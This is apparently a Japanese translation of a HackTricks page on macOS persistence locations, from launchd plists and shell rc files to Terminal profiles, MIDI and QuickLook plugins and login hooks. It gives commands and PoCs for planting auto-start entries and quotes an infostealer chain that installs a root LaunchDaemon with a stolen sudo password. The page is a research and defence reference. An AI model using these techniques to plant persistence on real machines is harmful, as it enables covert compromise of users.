# <span class="translation-source-anchor" id="macos-auto-start"></span>macOSの自動起動

{{#include ../banners/hacktricks-training.md}}

このセクションは、ブログシリーズ「[**古き良きLaunchAgentsを超えて**](https://theevilbit.github.io/beyond/)」を大いに参考にしています。ファイルへの書き込みが後のコード実行につながる場所、その実行を引き起こすイベント、および必要な権限を特定することを目的としています。場所が存在するからといって、その仕組みが有効である証拠にはなりません。以下に記載したローカルでの確認はmacOS 26.5.2（2026年10月5日）で実施したものであり、すべてのmacOSリリースでの動作を保証するものではありません。

> [!NOTE]
> 「書き込みをトリガーとする」といっても、必ずしも「書き込み直後に実行される」という意味ではありません。ログイン時、特定のアプリケーションの起動時、またはユーザーが操作を行ったときにのみ読み込まれる場所もあります。すでに設定済みのジョブ内に書き込み可能なペイロードがあることと、新しいジョブを登録する権限があることも別の話です。手法を利用する前に、使い捨てのアカウントまたはVMでテストしてください。

## <span class="translation-source-anchor" id="sandbox-bypass"></span>サンドボックスの回避

> [!TIP]
> ここでは、ファイルに**書き込んで**、非常に**一般的な** **操作**を**待つ**だけで何かを実行できる**サンドボックス回避**に役立つ起動場所を紹介します。一定の**時間**の経過、またはサンドボックス内で通常実行できる**操作**によって実行できます。

### launchd

- サンドボックス回避に有用: [✅](https://emojipedia.org/check-mark-button)
- TCCの回避: [🔴](https://emojipedia.org/large-red-circle)

#### <span class="translation-source-anchor" id="locations"></span>場所

- **`/Library/LaunchAgents`**
  - **トリガー**: ユーザーのログイン（または明示的な登録）
  - ルート権限が必要
- **`/Library/LaunchDaemons`**
  - **トリガー**: システムの起動（または明示的な登録）
  - ルート権限が必要
- **`/System/Library/LaunchAgents`**
  - **トリガー**: ユーザーのログイン。Appleの保護されたシステム領域
- **`/System/Library/LaunchDaemons`**
  - **トリガー**: システムの起動。Appleの保護されたシステム領域
- **`~/Library/LaunchAgents`**
  - **トリガー**: 再ログイン

`~/Library/LaunchDaemons`という場所は`launchd`によるスキャン対象ではありません。ユーザーごとのジョブは`~/Library/LaunchAgents`に配置します。システムデーモンのディレクトリは`/Library/LaunchDaemons`です。スキャン対象の場所については、[Appleのlaunchd起動ガイド](https://developer.apple.com/library/archive/documentation/MacOSX/Conceptual/BPSystemStartup/Chapters/CreatingLaunchdJobs.html)に記載されています。

> [!TIP]
> 興味深いことに、**`launchd`** にはMach-Oセクション`__Text.__config`に埋め込まれたプロパティリストがあり、そこにはlaunchdが起動しなければならない、よく知られたほかのサービスが記載されています。さらに、これらのサービスには`RequireSuccess`、`RequireRun`、`RebootOnSuccess`を指定でき、これらはサービスが実行され、正常に完了しなければならないことを意味します。
>
> もちろん、コード署名のため変更できません。

#### <span class="translation-source-anchor" id="description--exploitation"></span>説明とエクスプロイト

**`launchd`** は、OS Xカーネルの起動時に実行される**最初の** **プロセス**であり、シャットダウン時に最後に終了するプロセスです。常に**PID 1**である必要があります。このプロセスは、次に示す**ASEP**の**plist**に記載された設定を**読み込んで実行**します。

- `/Library/LaunchAgents`：管理者がインストールしたユーザーごとのエージェント
- `/Library/LaunchDaemons`：管理者がインストールしたシステム全体のデーモン
- `/System/Library/LaunchAgents`：Appleが提供するユーザーごとのエージェント。
- `/System/Library/LaunchDaemons`：Appleが提供するシステム全体のデーモン。

ユーザーがログインすると、`launchd`はそのユーザーの権限で、ユーザー自身の`~/Library/LaunchAgents`にあるplistを読み込みます。ジョブは各キーに従って起動されます。plistを読み込んだだけで、プロセスがただちに実行されるわけではありません。

**エージェントとデーモンの主な違いは、エージェントはユーザーのログイン時に読み込まれ、デーモンはシステム起動時に読み込まれることです**（sshのように、ユーザーがシステムにアクセスする前に実行される必要があるサービスがあるためです）。また、エージェントはGUIを使用できますが、デーモンはバックグラウンドで実行する必要があります。

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN" "http://www.apple.com/DTDs/PropertyList-1.0.dtd">
<plist version="1.0">
<dict>
    <key>Label</key>
        <string>com.apple.someidentifier</string>
    <key>ProgramArguments</key>
    <array>
        <string>/bin/sh</string>
        <string>-c</string>
        <string>touch /tmp/launched</string>
    </array>
    <key>RunAtLoad</key><true/> <!--Execute at system startup-->
    <key>StartInterval</key>
    <integer>800</integer> <!--Execute each 800s-->
    <key>KeepAlive</key>
    <dict>
        <key>SuccessfulExit</key><false/> <!--Re-execute if exit unsuccessful-->
        <!--If previous is true, then re-execute in successful exit-->
    </dict>
</dict>
</plist>
```

`ProgramArguments`の各要素は個別の引数です。`launchd`は、単一の文字列をシェルコマンドとして解析しません。上記の修正版の例は、読み込まずに`plutil -lint /path/to/example.plist`を使って構文を確認できます。`ProgramArguments`、`RunAtLoad`、`KeepAlive`については、ローカルの`man launchd.plist`を参照してください。

#### <span class="translation-source-anchor" id="file-event-triggers-in-existing-jobs"></span>既存のジョブにおけるファイルイベントのトリガー

**すでに読み込まれている**エージェントまたはデーモンは、指定したパスに変更があったときに起動するよう`WatchPaths`を設定できます。`QueueDirectories`はディレクトリが空でない間ジョブを起動し、`StartOnMount`はボリュームのマウント時に起動します。[Appleのlaunchdガイド](https://developer.apple.com/library/archive/documentation/MacOSX/Conceptual/BPSystemStartup/Chapters/CreatingLaunchdJobs.html#//apple_ref/doc/uid/10000172i-CH2-SW9)には、`WatchPaths`と`QueueDirectories`の例が掲載されています。監視対象のファイルへの書き込みによって**設定済みのジョブ**が実行されます。書き込みを行う側が、そのジョブの実行ファイル、スクリプト、またはジョブが解釈するデータも制御できる場合に限り、任意のコードを実行できます。スキャンまたは登録される場所の外に新しいplistを書き込んだだけでは、読み込まれません。

この自己クリーンアップ型PoCは、一意の名前を付けた**一時的なユーザーエージェント**を登録し、自身が監視するファイルだけを変更してから、エージェントを削除します。macOS 26.5.2で、ログアウトも再起動もせずに正常に実行できました。

```python
import os, pathlib, plistlib, subprocess, tempfile, time, uuid

label = f"org.hacktricks.watchtest.{uuid.uuid4().hex}"
target = f"gui/{os.getuid()}"
with tempfile.TemporaryDirectory(prefix="ht-watch-") as root:
    base = pathlib.Path(root)
    watched, marker, plist = base / "watched", base / "ran", base / "agent.plist"
    watched.write_text("before\n")
    plist.write_bytes(plistlib.dumps({
        "Label": label,
        "ProgramArguments": ["/usr/bin/touch", str(marker)],
        "WatchPaths": [str(watched)],
        "RunAtLoad": False,
    }))
    subprocess.run(["launchctl", "bootstrap", target, str(plist)], check=True)
    try:
        marker.unlink(missing_ok=True)
        watched.write_text("after\n")
        for _ in range(30):
            if marker.exists():
                break
            time.sleep(0.1)
        print("watch fired:", marker.exists())
    finally:
        subprocess.run(["launchctl", "bootout", f"{target}/{label}"], check=True)
```

ローカルでの実行では`watch fired: True`と表示され、`bootout`も成功しました。ここでは`launchctl bootstrap`を分離されたPoCの中でのみ使用しています。すでに読み込まれているジョブには**不要です**。既存のジョブを安全に評価するには、そのplistと解決後の`ProgramArguments`のパスを確認し、変更を加えずに、関連する実行ファイルまたは解釈されるファイルが書き込み可能かどうかを調べてください。

**ユーザーのログイン前に実行する必要があるエージェント**もあり、これらは**PreLoginAgents**と呼ばれます。たとえば、ログイン時に支援技術を提供するのに役立ちます。これらは`/Library/LaunchAgents`にもあります（例は[**こちら**](https://github.com/HelmutJ/CocoaSampleCode/tree/master/PreLoginAgents)）。

> [!TIP]
> 新しいデーモンまたはエージェントの設定ファイルは、次回の再起動後、または`launchctl load <target.plist>`を使用すると**読み込まれます**。`launchctl -F <file>`拡張子のない.plistファイルも**読み込むことができます**。（ただし、これらのplistファイルは再起動後に自動的に読み込まれません）。\
> `launchctl unload <target.plist>`を使って**アンロード**することもできます（それが指すプロセスは終了します）。
>
> **エージェント**または**デーモン** **の** **実行**を**妨げる** **何か**（オーバーライドなど）がないことを**確認する**には、次を実行します。 `sudo launchctl load -w /System/Library/LaunchDaemons/com.apple.smdb.plist`

現在のユーザーによって読み込まれているすべてのエージェントとデーモンを一覧表示します:

```bash
launchctl list
```

#### <span class="translation-source-anchor" id="example-malicious-launchdaemon-chain-password-reuse"></span>悪意あるLaunchDaemonの連鎖の例（パスワードの使い回し）

最近のmacOS情報窃取マルウェアは、**窃取したsudoパスワード**を再利用し、ユーザーエージェントとrootのLaunchDaemonを配置しました:<sup>[[1]](#references)</sup>

- エージェントのループを`~/.agent`に書き込み、実行可能にします。
- そのエージェントを指すplistを`/tmp/starter`に生成します。
- 盗んだパスワードを`sudo -S`で再利用して`/Library/LaunchDaemons/com.finder.helper.plist`にコピーし、所有者を`root:wheel`に設定して、`launchctl load`で読み込みます。
- 出力を切り離すため、`nohup ~/.agent >/dev/null 2>&1 &`でエージェントをサイレントに起動します。

```bash
printf '%s\n' "$pw" | sudo -S cp /tmp/starter /Library/LaunchDaemons/com.finder.helper.plist
printf '%s\n' "$pw" | sudo -S chown root:wheel /Library/LaunchDaemons/com.finder.helper.plist
printf '%s\n' "$pw" | sudo -S launchctl load /Library/LaunchDaemons/com.finder.helper.plist
nohup "$HOME/.agent" >/dev/null 2>&1 &
```
> [!WARNING]
> `/Library/LaunchDaemons`に置いたデーモンのplistは、ユーザー所有にしても安全にはなりません。`launchd`はシステムジョブに適切な所有権とアクセス許可を要求し、安全でないplistを拒否する場合があります。root所有のデーモンは、設定で別のアカウントが指定されていない限り、通常rootとして実行されます。ジョブの`UserName`、`GroupName`、所有権、および`launchctl`の診断情報を確認してください。plistの所有者名だけから実行ユーザーを推測しないでください。

#### <span class="translation-source-anchor" id="more-info-about-launchd"></span>launchdについての詳細

**`launchd`** は、**カーネル**から起動される**最初の**ユーザーモードプロセスです。プロセスの起動は**成功**しなければならず、**終了またはクラッシュしてはなりません**。いくつかの**終了シグナル**から**保護**されてさえいます。

`launchd`が最初に行うことの一つは、次のようなすべての**デーモン**を**起動する**ことです:

- 実行時刻に基づく**タイマーデーモン** :
  - `com.apple.atrun.plist`はmacOS 26.5.2で`StartInterval = 30`秒を指定して`/usr/libexec/atrun`を呼び出します。launchdがオーバーライドを別途保持するため、実際に有効かどうかはplistの`Disabled`キーと異なる場合があります。
  - `com.vix.cron.plist`は`/usr/lib/cron/tabs`にジョブがある場合に`/usr/sbin/cron`を呼び出します。`com.apple.systemstats.daily`は別のスケジュールサービスであり、cronデーモンではありません。
- 次のような**ネットワークデーモン** :
  - `org.cups.cups-lpd`: TCP（`SockType: stream`）で待ち受け、`SockServiceName: printer`を使用
    - SockServiceNameには、ポートまたは`/etc/services`に登録されたサービスを指定する必要があります
  - `com.apple.xscertd.plist`: TCPのポート1640で待ち受け
- 指定したパスが変更されたときに実行される**パス監視デーモン** :
  - `com.apple.postfix.master`: パス`/etc/postfix/aliases`を監視
- **IOKit通知デーモン**:
  - `com.apple.xartstorageremoted`: `"com.apple.iokit.matching" => { "com.apple.device-attach" => { "IOMatchLaunchStream" => 1 ...`
- **Machポート:**
  - `com.apple.xscertd-helper.plist`: `MachServices`エントリで名前`com.apple.xscertd.helper`を指定
- **ユーザーイベントエージェント:**
  - これは前述のものとは異なります。特定のイベントに応じて、launchdにアプリを起動させます。ただし、この場合に関係するメインバイナリは`launchd`ではなく、`/usr/libexec/UserEventAgent`です。SIPによって制限されているフォルダ /System/Library/UserEventPlugins/ からプラグインを読み込みます。各プラグインは、初期化子を`XPCEventModuleInitializer`キーで指定します。または、古いプラグインの場合は `CFPluginFactories`辞書のキー`FB86416D-6164-2070-726F-70735C216EC0`の下にある、そのプラグインの`Info.plist`で指定します。

### <span class="translation-source-anchor" id="shell-startup-files"></span>シェルの起動ファイル

解説: [https://theevilbit.github.io/beyond/beyond_0001/](https://theevilbit.github.io/beyond/beyond_0001/)<sup>[[2]](#references)</sup>\
解説（xterm）: [https://theevilbit.github.io/beyond/beyond_0018/](https://theevilbit.github.io/beyond/beyond_0018/)<sup>[[3]](#references)</sup>

- サンドボックスの回避に有用: [✅](https://emojipedia.org/check-mark-button)
- TCCの回避: [✅](https://emojipedia.org/check-mark-button)
  - ただし、これらのファイルを読み込むシェルを実行する、TCC回避機能を持つアプリを見つける必要があります

#### <span class="translation-source-anchor" id="locations-1"></span>場所

- **`~/.zshenv`**（または、新しいコンパイル済みファイル **`~/.zshenv.zwc`**）
  - **トリガー**: 非対話型の`zsh -c`を含む、通常のzshの起動。`zsh -f`ではユーザーの起動ファイルをスキップします。
- **`~/.zshrc`**
  - **トリガー**: 対話型zshの起動。
- **`~/.zprofile`, `~/.zlogin`**
  - **トリガー**：ログイン zsh の起動時。これらはそれぞれ `.zshrc` の前後に読み込まれます。
- **`/etc/zshenv`, `/etc/zprofile`, `/etc/zshrc`, `/etc/zlogin`**
  - **トリガー**：zsh でターミナルを開く
  - root 権限が必要
- **`~/.zlogout`**
  - **トリガー**：ログイン zsh が正常終了したとき。すべてのターミナルやシェルの終了時ではありません。
- **`/etc/zlogout`**
  - **トリガー**：zsh でターミナルを終了する
  - root 権限が必要
- 詳しくは：**`man zsh`**
- **`~/.bashrc`**
  - **トリガー**：対話型の**非ログイン** Bash を起動する。対話型ログイン Bash では、ログインファイルから明示的に読み込まれた場合にのみ読み込まれます。
- **`~/.bash_profile`, `~/.bash_login`, `~/.profile`**
  - **トリガー**：ログイン Bash を起動する。この順序で最初に読み取り可能なファイルが実行されます。先行するいずれかのファイルが存在する場合、`~/.profile` はスキップされます。
- **`/etc/profile`**
  - **トリガー**：ログイン Bash を起動する。変更には root 権限が必要です。
- **`~/.tcshrc`**、または存在しない場合は **`~/.cshrc`**
  - **トリガー**：この Mac で、非対話型の `tcsh -c` を含めて `tcsh` を起動する。ユーザーが実際に `tcsh` を呼び出す必要があります。macOS のデフォルトシェルではありません。
- **`~/.login`**
  - **トリガー**：rc ファイルの読み込み後にログイン `tcsh` を起動する。
- `~/.xinitrc`, `~/.xserverrc`, `/opt/X11/etc/X11/xinit/xinitrc.d/`
  - **トリガー**：xterm で起動する想定ですが、**インストールされていません**。インストール後も次のエラーが発生します：xterm: `DISPLAY is not set`<sup>[[3]](#references)</sup>

#### <span class="translation-source-anchor" id="description--exploitation-1"></span>説明と悪用

`zsh` や `bash` などのシェル環境を開始すると、**特定の起動ファイルが実行されます**。現在、macOS では `/bin/zsh` がデフォルトのシェルです。Terminal や SSH がログインシェルまたは対話型シェルのどちらを起動するかは、その設定によって異なります。上記のすべてのファイルが毎回のセッションで実行されるとは限りません。macOS には `bash` と `sh` もありますが、使用するには明示的に呼び出す必要があります。<sup>[[2]](#references)</sup> [zsh の起動ファイルに関するリファレンス](https://zsh.sourceforge.io/Doc/Release/Files.html)では、読み込み順、`ZDOTDIR` による上書き、および `.zwc` の規則が説明されています。

以下の読み取り専用の実験では、macOS 26.5.2 で使い捨ての `ZDOTDIR` を使用しました。実際のシェル起動ファイルは変更せず、どのユーザーファイルが読み込まれたかを示します。

```bash
lab=$(mktemp -d)
for name in zshenv zprofile zshrc zlogin zlogout; do
  printf 'print -r -- %s >> "$ZDOTDIR/seen"\n' "$name" > "$lab/.$name"
done
for flags in -c -ic -lc -lic; do
  : > "$lab/seen"
  ZDOTDIR="$lab" /bin/zsh "$flags" ':'
  printf '%s: %s\n' "$flags" "$(tr '\n' ' ' < "$lab/seen")"
done
rm -r "$lab"
```

観測された順序は次のとおりです。`-c`：`zshenv`、`-ic`：`zshenv zshrc`、`-lc`：`zshenv zprofile zlogin`、`-lic`：`zshenv zprofile zshrc zlogin zlogout`。`ZDOTDIR` は、代替ディレクトリを指すようあらかじめ設定しておく必要があります。任意のディレクトリにファイルを書き込むだけでは不十分です。

[Bash の起動に関するリファレンス](https://www.gnu.org/software/bash/manual/html_node/Bash-Startup-Files.html)では、ログインシェルと対話型シェルが区別されています。macOS 26.5.2 のテストマシンで、4 つすべてのユーザー起動ファイルを含む分離された `HOME` を使ったところ、次の結果になりました：`bash -c` → なし、`bash -ic` → `.bashrc`、`bash -lc` と `bash -lic` → `.bash_profile` のみ。`.bash_profile` を削除すると、ログイン Bash は `.bash_login` を読み込み、それも削除すると次に `.profile` を読み込みました。`BASH_ENV` を使えば非対話型 Bash にファイルを指定できますが、この環境変数は呼び出し元のプロセスですでに設定されている必要があります。ログイン Bash で明示的に `exit` を実行すると、`~/.bash_logout` も読み込まれることがあります。

ローカルの`tcsh(1)`マニュアルに、個別の起動順序が記載されています。使い捨ての`HOME`を用意して`/bin/tcsh -c :`を実行すると、`.tcshrc`を読み込みます。`.tcshrc`がない場合は`.cshrc`を読み込みます。使い捨てのログイン`tcsh`は`.tcshrc`と`.login`を読み込みました。この確認では、一時ファイルのみを作成して削除しました。

### <span class="translation-source-anchor" id="re-opened-applications"></span>再度開かれたアプリケーション

> [!CAUTION]
> 該当するエクスプロイトを設定してログアウト後に再ログインしても、あるいは再起動しても、テストではアプリは実行されませんでした。これらの操作を行う際、アプリを起動しておく必要がある可能性があります。

**解説**: [https://theevilbit.github.io/beyond/beyond_0021/](https://theevilbit.github.io/beyond/beyond_0021/)<sup>[[4]](#references)</sup>

- サンドボックスの回避に有効: [✅](https://emojipedia.org/check-mark-button)
- TCCの回避: [🔴](https://emojipedia.org/large-red-circle)

#### <span class="translation-source-anchor" id="location"></span>場所

- **`~/Library/Preferences/ByHost/com.apple.loginwindow.<UUID>.plist`**
  - **トリガー**: 再起動時にアプリケーションを再度開く

#### <span class="translation-source-anchor" id="description--exploitation-2"></span>説明とエクスプロイト

再度開くすべてのアプリケーションは、plist `~/Library/Preferences/ByHost/com.apple.loginwindow.<UUID>.plist`<sup>[[4]](#references)</sup>内にあります

再度開くアプリケーションに自分のアプリを起動させるには、**自分のアプリをリストに追加する**だけです。

UUIDは、そのディレクトリの一覧を表示するか、`ioreg -rd1 -c IOPlatformExpertDevice | awk -F'"' '/IOPlatformUUID/{print $4}'`を使って確認できます

再度開かれるアプリケーションを確認するには、次のようにします:

```bash
defaults -currentHost read com.apple.loginwindow TALAppsToRelaunchAtLogin
#or
plutil -p ~/Library/Preferences/ByHost/com.apple.loginwindow.<UUID>.plist
```

**このリストにアプリケーションを追加する**には、次のようにします:

```bash
# Adding iTerm2
/usr/libexec/PlistBuddy -c "Add :TALAppsToRelaunchAtLogin: dict" \
    -c "Set :TALAppsToRelaunchAtLogin:$:BackgroundState 2" \
    -c "Set :TALAppsToRelaunchAtLogin:$:BundleID com.googlecode.iterm2" \
    -c "Set :TALAppsToRelaunchAtLogin:$:Hide 0" \
    -c "Set :TALAppsToRelaunchAtLogin:$:Path /Applications/iTerm.app" \
    ~/Library/Preferences/ByHost/com.apple.loginwindow.<UUID>.plist
```

### <span class="translation-source-anchor" id="terminal-preferences"></span>「ターミナル」の環境設定

解説: [https://theevilbit.github.io/beyond/beyond_0020/](https://theevilbit.github.io/beyond/beyond_0020/)<sup>[[5]](#references)</sup>

- サンドボックスの回避に有効: [✅](https://emojipedia.org/check-mark-button)
- TCCの回避: [✅](https://emojipedia.org/check-mark-button)
  - ターミナルは、使用するユーザーのFDA権限を持つ

#### <span class="translation-source-anchor" id="location-1"></span>場所

- **`~/Library/Preferences/com.apple.Terminal.plist`**
  - **トリガー**: 起動コマンドを含むシェル設定のプロファイルを使って、新しいターミナルウィンドウまたはタブを開く

#### <span class="translation-source-anchor" id="description--exploitation-3"></span>説明とエクスプロイト

**`~/Library/Preferences`** には、アプリケーションのユーザー設定が保存されています。これらの設定の一部には、**ほかのアプリケーションやスクリプトを実行する**ための構成が含まれる場合があります。<sup>[[5]](#references)</sup>

たとえば、Terminalでは起動時にコマンドを実行できます。

<figure><img src="../images/image (1148).png" alt="" width="495"><figcaption></figcaption></figure>

この設定は、**`~/Library/Preferences/com.apple.Terminal.plist`** ファイルに次のように反映されます。

```bash
[...]
"Window Settings" => {
    "Basic" => {
      "CommandString" => "touch /tmp/terminal_pwn"
      "Font" => {length = 267, bytes = 0x62706c69 73743030 d4010203 04050607 ... 00000000 000000cf }
      "FontAntialias" => 1
      "FontWidthSpacing" => 1.004032258064516
      "name" => "Basic"
      "ProfileCurrentVersion" => 2.07
      "RunCommandAsShell" => 0
      "type" => "Window Settings"
    }
[...]
```

該当するプロファイルに起動コマンドが設定されていて、Terminalがその設定を読み込むと、そのプロファイルを使う新しいセッションでコマンドを実行できます。[Appleの現行のTerminalガイド](https://support.apple.com/guide/terminal/trmlshll/mac)では、プロファイルごとの**シェル → 起動**コマンドについて説明しています。そのプロファイルを使う新しいセッションを開始せずにTerminalを開くだけでは不十分です。以下の設定変更は、調査用Macでは**実行されていません**。

CLIから次のように追加できます。

```bash
# Add
/usr/libexec/PlistBuddy -c "Set :\"Window Settings\":\"Basic\":\"CommandString\" 'touch /tmp/terminal-start-command'" $HOME/Library/Preferences/com.apple.Terminal.plist
/usr/libexec/PlistBuddy -c "Set :\"Window Settings\":\"Basic\":\"RunCommandAsShell\" 0" $HOME/Library/Preferences/com.apple.Terminal.plist

# Remove
/usr/libexec/PlistBuddy -c "Set :\"Window Settings\":\"Basic\":\"CommandString\" ''" $HOME/Library/Preferences/com.apple.Terminal.plist
```

### <span class="translation-source-anchor" id="terminal-scripts--other-file-extensions"></span>Terminalスクリプト／その他のファイル拡張子

- サンドボックスの回避に有用: [✅](https://emojipedia.org/check-mark-button)
- TCCの回避: [✅](https://emojipedia.org/check-mark-button)
  - Terminalが、使用するユーザーのFDA権限を利用する

#### <span class="translation-source-anchor" id="location-2"></span>場所

- **任意の場所**
  - **トリガー**: 対象の`.terminal`、`.command`、または`.tool`ファイルを開く

#### <span class="translation-source-anchor" id="description--exploitation-4"></span>説明と悪用方法

ユーザーが **`.terminal`** 設定ファイルを開くと、Terminalはそのプロファイルからセッションを作成できます。実行可能な **`.command`** ファイルや **`.tool`** ファイルもTerminalで開くことができます。これは明示的にファイルを開くことがトリガーであり、Terminalを開くだけで実行されるわけではありません。継承されるTCCアクセスの有無は、Terminalに実際に付与されている権限と、実行しようとする操作によって異なります。以下の過去の事例は、調査用Macでは実行されていません。

次の方法で試せます。

```bash
# Prepare the payload
cat > /tmp/test.terminal << EOF
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN" "http://www.apple.com/DTDs/PropertyList-1.0.dtd">
<plist version="1.0">
<dict>
	<key>CommandString</key>
	<string>/usr/bin/touch /tmp/ht-terminal-file-marker</string>
	<key>ProfileCurrentVersion</key>
	<real>2.0600000000000001</real>
	<key>RunCommandAsShell</key>
	<false/>
	<key>name</key>
	<string>exploit</string>
	<key>type</key>
	<string>Window Settings</string>
</dict>
</plist>
EOF

# Trigger it
open /tmp/test.terminal

# After inspecting the marker, remove the disposable file and marker:
rm -f /tmp/test.terminal /tmp/ht-terminal-file-marker
```

拡張子に **`.command`** や **`.tool`** を使い、通常のシェルスクリプトの内容にすることもできます。これらのファイルもTerminalで開かれます。

> [!CAUTION]
> Terminalに**フルディスクアクセス**が許可されていれば、その操作を完了できます（実行されるコマンドはターミナルウィンドウに表示されます）。

### <span class="translation-source-anchor" id="audio-plugins"></span>オーディオプラグイン

解説: [https://theevilbit.github.io/beyond/beyond_0013/](https://theevilbit.github.io/beyond/beyond_0013/)<sup>[[6]](#references)</sup>\
解説: [https://posts.specterops.io/audio-unit-plug-ins-896d3434a882](https://posts.specterops.io/audio-unit-plug-ins-896d3434a882)<sup>[[7]](#references)</sup>

- サンドボックスの回避に有効: [✅](https://emojipedia.org/check-mark-button)
- TCCの回避: [🟠](https://emojipedia.org/large-orange-circle)
  - 追加のTCCアクセスを得られる可能性があります

#### <span class="translation-source-anchor" id="location-3"></span>場所

- **`/Library/Audio/Plug-Ins/HAL`**
  - root権限が必要
  - **トリガー**: Core Audioサーバーが互換性のあるHALデバイスプラグインを読み込む。サーバーの再起動によって再検出が行われる場合がある
- **`/Library/Audio/Plug-ins/Components`**
  - root権限が必要
  - **トリガー**: オーディオホストがインストールされたAudio Unitを検出してインスタンス化する
- **`~/Library/Audio/Plug-ins/Components`**
  - **トリガー**: オーディオホストがインストールされたAudio Unitを検出してインスタンス化する
- **`/System/Library/Components`**
  - Appleが提供するシステム保護された場所
  - **トリガー**: オーディオホストが一致するシステムコンポーネントをインスタンス化する

#### <span class="translation-source-anchor" id="description"></span>説明

以前の解説によると、**一部のオーディオプラグインをコンパイル**して読み込ませることが可能です。<sup>[[6]](#references)[[7]](#references)</sup>

HALデバイスプラグインとAudio Unitは、別々の読み込み経路を使用します。[AppleのAudio Unitホスティングガイド](https://developer.apple.com/library/archive/documentation/MusicAudio/Conceptual/CoreAudioOverview/ARoadmaptoCommonTasks/ARoadmaptoCommonTasks.html) によると、ホストはコンポーネントを見つけてインスタンス化する必要があります。スキャンディレクトリにコピーしたり、`coreaudiod`を再起動したりしただけでは、実行された証拠にはなりません。AUv2プラグインはホストプロセス内で実行されます。一方、[Appleの現行Audio Unitガイダンス](https://developer.apple.com/documentation/audiotoolbox/incorporating-audio-effects-and-instruments)によると、macOSではAUv3はデフォルトで別のプロセスで実行されます。署名、サンドボックス、ライブラリ検証のゲートは、ホストによって異なります。調査用Macにはオーディオプラグインをインストールも実行もしていません。

### <span class="translation-source-anchor" id="coremidi-drivers-midiserver"></span>CoreMIDIドライバ（MIDIServer）

解説: [https://codecolor.ist/2019/11/21/two-macos-persistence-tricks-abusing-plugins/](https://codecolor.ist/2019/11/21/two-macos-persistence-tricks-abusing-plugins/)<sup>[[53]](#references)</sup>

- サンドボックスの回避に有効: [✅](https://emojipedia.org/check-mark-button)
  - コードはアプリのサンドボックスではなく、`MIDIServer`プロセス内で実行されます
- TCCの回避: [🔴](https://emojipedia.org/large-red-circle)
  - `MIDIServer`は独自の`seatbelt`サンドボックスプロファイルで実行される

#### <span class="translation-source-anchor" id="location-4"></span>場所

- **`~/Library/Audio/MIDI Drivers/*.plugin`**
  - root権限は不要（ユーザーが書き込み可能）
  - **トリガー**：`MIDIServer`の起動または再起動。CoreMIDIを使用するプロセスが初めてあると、オンデマンドで起動される（*Audio MIDI設定*、GarageBand、DAW、またはWebMIDIを使用するページを開くなど）
- **`/Library/Audio/MIDI Drivers/*.plugin`**
  - root権限が必要
  - **トリガー**：上記と同じ

#### <span class="translation-source-anchor" id="description--exploitation-5"></span>説明と悪用方法

Appleの`MIDIServer`（`/System/Library/Frameworks/CoreMIDI.framework/MIDIServer`）は、`Audio/MIDI Drivers`ディレクトリからMIDI**ドライバ**バンドルを読み込む。このバイナリはAppleの署名付きだが、`com.apple.security.cs.disable-library-validation`エンタイトルメントが付与されているため、**未署名、または別のチームによるアドホック署名**のバンドルを読み込み、別の Apple所有のプロセス内で、**root権限なし**にコードを実行できる。<sup>[[53]](#references)</sup>

macOS 26で確認済み（読み取り専用）：

```bash
# user-writable, no root needed
ls -ld ~/Library/"Audio/MIDI Drivers"            # exists, owned by the user
codesign -d --entitlements :- /System/Library/Frameworks/CoreMIDI.framework/MIDIServer 2>/dev/null \
  | grep disable-library-validation              # -> com.apple.security.cs.disable-library-validation
```

ドライバは`MIDIDriverInterface`ファクトリをエクスポートする標準的なバンドルである。ファクトリまたはコンストラクタにペイロードを配置すると、`MIDIServer`がドライバを列挙した時点で実行される。ビルドして`~/Library/Audio/MIDI Drivers/Evil.plugin`として配置し、ログアウトや再起動なしで読み込みをトリガーする：

```bash
# starts MIDIServer, which scans the driver directories
open -a "Audio MIDI Setup"
```

### <span class="translation-source-anchor" id="quicklook-plugins"></span>QuickLookプラグイン

解説：[https://theevilbit.github.io/beyond/beyond_0012/](https://theevilbit.github.io/beyond/beyond_0012/)<sup>[[8]](#references)</sup>

- サンドボックスの回避に有効：[✅](https://emojipedia.org/check-mark-button)
- TCCの回避：[🟠](https://emojipedia.org/large-orange-circle)
  - 追加のTCCアクセスを得られる場合がある

#### <span class="translation-source-anchor" id="location-5"></span>場所

- `/System/Library/QuickLook`
- `/Library/QuickLook`
- `~/Library/QuickLook`
- `/Applications/AppNameHere/Contents/Library/QuickLook/`
- `~/Applications/AppNameHere/Contents/Library/QuickLook/`

#### <span class="translation-source-anchor" id="description--exploitation-6"></span>説明と悪用方法

QuickLookプラグインは、**ファイルのプレビューを表示する**（Finderでファイルを選択してスペースバーを押す）と、そのファイル形式に対応する**プラグイン**がインストールされている場合に実行できる。<sup>[[8]](#references)</sup>

独自のQuickLookプラグインをコンパイルし、前述の場所のいずれかに配置して読み込ませた後、対応するファイルを選択してスペースバーを押すことで実行できる。

これらのパスは旧式の`.qlgenerator`バンドルを指す。[AppleのQuick Lookアーキテクチャガイド](https://developer.apple.com/library/archive/documentation/UserExperience/Conceptual/Quicklook_Programming_Guide/Articles/QLArchitecture.html)では、検索順序と対応するファイル形式について 説明されている。現在のQuick Lookの**アプリ拡張機能**はアプリにパッケージ化されており、登録方法と実行規則が異なる。ジェネレータが存在するからといって、型の選択で優先されるとも、Finder自体でそのコードが実行されるとも限りません。レガシーなジェネレータの仕組みについて、ドキュメントとディレクトリの存在を確認しました。調査用Macにはジェネレータはインストールも読み込みもされていません。

### <span class="translation-source-anchor" id="loginlogout-hooks"></span>~~ログイン／ログアウトフック~~

> [!CAUTION]
> ユーザーのLoginHookでもrootのLogoutHookでも、私の環境では動作しませんでした

**解説**: [https://theevilbit.github.io/beyond/beyond_0022/](https://theevilbit.github.io/beyond/beyond_0022/)<sup>[[9]](#references)</sup>

- サンドボックスの回避に有効: [✅](https://emojipedia.org/check-mark-button)
- TCCの回避: [🔴](https://emojipedia.org/large-red-circle)

#### <span class="translation-source-anchor" id="location-6"></span>場所

- `defaults write com.apple.loginwindow LoginHook /Users/$USER/hook.sh`のようなものを実行できる必要があります
  - `Lo`の場所: `~/Library/Preferences/com.apple.loginwindow.plist`

非推奨ですが、ユーザーのログイン時にコマンドを実行するために使えます。<sup>[[9]](#references)</sup>

```bash
cat > $HOME/hook.sh << EOF
#!/bin/bash
echo 'My is: \`id\`' > /tmp/login_id.txt
EOF
chmod +x $HOME/hook.sh
